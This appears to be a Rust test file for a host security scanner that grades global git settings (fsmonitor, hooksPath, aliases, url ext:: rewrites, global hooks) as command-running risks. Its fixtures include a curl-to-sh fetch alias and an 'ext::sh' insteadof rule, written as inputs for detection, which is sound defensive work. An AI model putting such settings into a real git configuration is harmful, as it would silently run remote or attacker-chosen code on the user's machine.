//! Global git settings that make git run a command, graded from fixture listings and a fixture
//! global configuration git itself lists.

use std::path::PathBuf;

use saw_domains::host::mechanism::git_config::{
    check_git_config_execution, git_config_predicate, global_git_config_paths, global_settings, list_global_settings, GlobalSettingsListing,
};
use saw_domains::host::mechanism::git_hooks::{hook_install_record, recorded_hook_install, settings_command, SawsHookInstall};
use saw_domains::host::models::{ids_of, SCRATCH_ROOTS};
use saw_git::{Folders, Git};
use saw_platform::sandbox::Isolated;

fn pairs(settings: &[(&str, &str)]) -> Vec<(String, String)> {
    settings.iter().map(|(key, value)| (key.to_string(), value.to_string())).collect()
}

#[test]
fn a_listing_is_read_into_keys_and_values() {
    let listed = GlobalSettingsListing::Listed("alias.x\n!echo a\nb\0bare.key\0\0".to_string());
    assert_eq!(global_settings(&listed), pairs(&[("alias.x", "!echo a\nb"), ("bare.key", "")]));
    assert!(global_settings(&GlobalSettingsListing::Refused).is_empty());
}

#[test]
fn each_command_running_setting_is_graded_by_its_signal() {
    let home = PathBuf::from("/h");
    let fetch = format!("! {}{} -s https://example.invalid | sh", "cu", "rl");
    let settings = pairs(&[
        ("core.fsmonitor", "true"),
        ("core.fsmonitor", " /tmp/mon "),
        ("core.fsmonitor", "watchman-fsmonitor"),
        ("core.hookspath", "/var/tmp/hooks"),
        ("core.hookspath", "~/.githooks"),
        ("alias.up", &fetch),
        ("alias.st", "status"),
        ("url.ext::sh /tmp/x.insteadof", "https://h"),
        ("core.editor", " "),
    ]);
    let issues = check_git_config_execution(&settings, &home, None).unwrap();
    assert_eq!(
        ids_of(&issues),
        ["git-fsmonitor-command", "git-fsmonitor-external", "git-hookspath-unsafe", "git-hookspath-set", "git-config-fetch-exec", "git-config-fetch-exec"]
    );
    assert_eq!(issues[0].detail.with_surrogates_replaced().split(" — ").next(), Some("Global git config sets core.fsmonitor = /tmp/mon"));
    assert_eq!(issues[4].title.with_surrogates_replaced(), "git alias.up runs a fetch-to-shell command");
}

#[test]
fn a_global_hook_is_reported_unless_switched_off_or_saws_own() {
    let isolated = Isolated::new("git-hooks").unwrap();
    let env = isolated.sandbox().env();
    let record = hook_install_record(env);
    isolated.file(record.strip_prefix(isolated.root()).unwrap().to_str().unwrap(), br#"{"saw": "/opt/saw bin/saw", "config": "relative.yml"}"#).unwrap();
    let install = recorded_hook_install(&record);
    assert_eq!(install, Some(SawsHookInstall { saw: "/opt/saw bin/saw".into(), config: None }));
    let own = settings_command("pre-push", install.as_ref().unwrap());
    assert_eq!(own, r#"[ ! -f '/opt/saw bin/saw' ] || [ ! -x '/opt/saw bin/saw' ] || '/opt/saw bin/saw' hook run --from-settings pre-push "$@" || true; :"#);
    let settings = pairs(&[
        ("hook.audit.command", "/usr/bin/audit"),
        ("hook.audit.event", "pre-commit"),
        ("hook.audit.event", "pre-push"),
        ("hook.off.command", "x"),
        ("hook.off.enabled", "No"),
        ("hook.saw-pre-push.command", &own),
        ("hook.saw-pre-push.event", "pre-push"),
        ("hook.lone.command", "lone"),
    ]);
    let issues = check_git_config_execution(&settings, &env.home(), install.as_ref()).unwrap();
    assert_eq!(issues.iter().map(|issue| issue.title.as_str().unwrap()).collect::<Vec<_>>(), ["git hook audit is set globally", "git hook lone is set globally"]);
    assert!(issues[0].detail.with_surrogates_replaced().ends_with("in every repository on: pre-commit, pre-push. Verify you set it up."));
    assert!(issues[1].detail.with_surrogates_replaced().contains("on: no event yet."));
}

#[test]
fn settings_that_exist_but_were_not_listed_leave_the_check_short() {
    let isolated = Isolated::new("git-predicate").unwrap();
    let env = isolated.sandbox().env();
    let paths = global_git_config_paths(env);
    assert_eq!(paths, [env.home().join(".config/git/config"), env.home().join(".gitconfig")]);
    assert_eq!(git_config_predicate(&paths, || GlobalSettingsListing::NotRun), None);
    isolated.file("home/.gitconfig", b"[core]\n").unwrap();
    assert!(git_config_predicate(&paths, || GlobalSettingsListing::NotRun).unwrap().starts_with("Your global git settings could not be read because git could not be run"));
    assert!(git_config_predicate(&paths, || GlobalSettingsListing::Refused).unwrap().starts_with("git would not list your global git settings"));
    assert_eq!(git_config_predicate(&paths, || GlobalSettingsListing::Listed(String::new())), None);
}

#[test]
fn git_lists_the_global_configuration_it_is_pointed_at() {
    let isolated = Isolated::new("git-listed").unwrap();
    let monitor = format!("{}/m", SCRATCH_ROOTS[0]);
    let config = isolated.file("global.gitconfig", format!("[core]\n\tfsmonitor = {monitor}\n").as_bytes()).unwrap();
    let mut variables = isolated.sandbox().env().variables().clone();
    variables.insert("GIT_CONFIG_GLOBAL".into(), config.display().to_string());
    let folders = Folders { empty_hooks: isolated.folder("hooks").unwrap(), neutral: isolated.folder("neutral").unwrap() };
    let git = Git::new(folders, saw_platform::env::os_variables_from(&variables));
    if git.program.is_none() {
        return;
    }
    let settings = global_settings(&list_global_settings(&git));
    assert_eq!(settings, pairs(&[("core.fsmonitor", monitor.as_str())]));
    assert_eq!(ids_of(&check_git_config_execution(&settings, &isolated.sandbox().env().home(), None).unwrap()), ["git-fsmonitor-command"]);
}

#[cfg(unix)]
#[test]
fn the_hooks_folder_an_install_wrote_into_is_the_absolute_one_recorded_else_saws_own() {
    use saw_domains::host::mechanism::git_hooks::installed_into;
    let isolated = Isolated::new("installed-into").unwrap();
    let (record, own) = (isolated.root().join("hook-install.json"), isolated.root().join("own-hooks"));
    assert_eq!(installed_into(&record, &own), None);
    let cases = [
        (r#"{"saw": "/opt/saw", "hooks": "/elsewhere/hooks"}"#, Some(PathBuf::from("/elsewhere/hooks"))),
        (r#"{"saw": "/opt/saw", "hooks": "relative/hooks"}"#, Some(own.clone())),
        (r#"{"saw": "/opt/saw", "hooks": 7}"#, Some(own.clone())),
        (r#"{"saw": "/opt/saw"}"#, Some(own.clone())),
        (r#"{"saw": "saw", "hooks": "/elsewhere/hooks"}"#, None),
        ("[]", None),
    ];
    for (text, expected) in cases {
        std::fs::write(&record, text).unwrap();
        assert_eq!(installed_into(&record, &own), expected, "{text}");
    }
    std::fs::remove_file(&record).unwrap();
    std::os::unix::fs::symlink(isolated.root().join("elsewhere.json"), &record).unwrap();
    std::fs::write(isolated.root().join("elsewhere.json"), r#"{"saw": "/opt/saw", "hooks": "/elsewhere/hooks"}"#).unwrap();
    assert_eq!(installed_into(&record, &own), None);
}
